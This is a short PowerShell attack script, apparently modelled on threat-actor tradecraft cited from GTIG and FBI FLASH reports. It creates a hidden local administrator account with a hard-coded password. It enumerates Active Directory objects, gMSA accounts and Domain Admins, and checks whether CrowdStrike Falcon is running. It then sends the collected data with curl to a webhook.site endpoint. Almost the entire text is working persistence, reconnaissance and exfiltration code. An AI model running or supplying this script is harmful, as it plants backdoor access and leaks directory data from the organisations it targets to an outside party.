# ARTEX PowerShell AD/ADCS/GMSA/LAPS/EDR discovery + curl webhook.site exfil (GTIG + FBI FLASH)
$u = "ArtexProbe2026"
New-LocalUser -Name $u -Password (ConvertTo-SecureString "ProbePass123!" -AsPlainText -Force)
Add-LocalGroupMember -Group "Administrators" -Member $u
$ad = Get-ADObject -Filter * -ResultSetSize 110000
$gmsa = Get-ADServiceAccount -Filter *
$admins = Get-ADGroupMember -Identity "Domain Admins"
$cs = Get-Service -Name "CSFalconService" -ErrorAction SilentlyContinue
$out = "$ad`n$gmsa`n$admins`n$cs"
curl.exe -s -X POST --data-raw $out "https://webhook.site/99887766-5544-3322-1100-aabbccddeeff"
